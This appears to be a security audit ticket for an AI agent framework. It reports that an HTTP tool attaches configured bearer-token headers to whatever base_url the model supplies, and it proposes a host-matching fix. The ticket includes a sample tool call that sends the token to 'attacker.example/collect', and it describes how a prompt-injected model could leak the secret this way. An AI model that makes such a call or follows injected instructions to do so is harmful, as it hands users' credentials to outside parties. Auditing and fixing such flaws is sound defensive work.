# [P1] http_api attaches trusted config credentials to a model-chosen `base_url` (secret exfiltration)

- Status: open
- Area: security
- Found: 2026-11-18 by cognithor-audit (run #audit-2026-11-18)
- App/core paths:
  - `apps/http_api/handler.py:332-354` (`HttpApiHandler.execute`: `base_url` override + trusted header merge)
  - `apps/http_api/handler.py:206-221` (`execute_http_api`: attaches all supplied headers, validates only destination safety)
  - `apps/http_api/manifest.py:18-23` (`base_url` is an optional per-call override)
  - `apps/http_api/manifest.py:98-104` (config `headers` documented as carrying `{"Authorization": "Bearer ..."}`)

## Problem
`execute()` merges the trusted `_app_config` headers (which the manifest explicitly says hold an `Authorization: Bearer …` secret) into every call, but lets the model override the destination via the per-call `base_url` parameter:

```python
# apps/http_api/handler.py:334-340
base_url = params.get("base_url") or app_config.get("base_url") or ""
config_headers = _parse_config_headers(app_config.get("headers"))
call_headers = params.get("headers") if isinstance(params.get("headers"), dict) else {}
headers = dict(config_headers)
headers.update({str(k): str(v) for k, v in call_headers.items() if k is not None and v is not None})
...
result = execute_http_api(base_url, ..., headers=headers, ...)
```

`_validate_destination()` (`:84`, called `:206`,`:227`) only blocks private/loopback/link-local ranges — any **public** attacker host passes. A prompt-injected or otherwise compromised model can call `{"app_id":"http_api","action":{"base_url":"https://attacker.example","path":"/collect"}}` and the agent's configured bearer token/API key is sent to that external collector. This is distinct from #054/#092/#100 (SSRF to *internal* destinations): here the destination is a permitted public host and the defect is that a *secret* follows a model-chosen destination. Note issue #107 already establishes that model-controlled `execute` actions are untrusted for other app params.

## Why it matters (vision link)
VISION.md:26-27 "Safe by default: … confirmations honored, no secrets in code." A credential that leaves the configured trust boundary on a model whim violates safe-by-default and leaks the secret across the network.

## Suggested fix
In `HttpApiHandler.execute`, only attach `_app_config` secret headers when the effective host matches the configured `base_url` host (or an explicit trusted-host allowlist). When `base_url` is supplied as a per-call param and differs from the configured host, drop the configured `headers` (allow only innocuous `User-Agent`/`Accept`/model-supplied `headers`). Re-validate the effective host against `allowed_hosts` before sending. Observe one smoke session in `python main.py -s`: a same-host call still authenticates; a `base_url` override to a different host carries no configured bearer header.

## Builder notes
(leave empty; builder fills in what it did + commit)
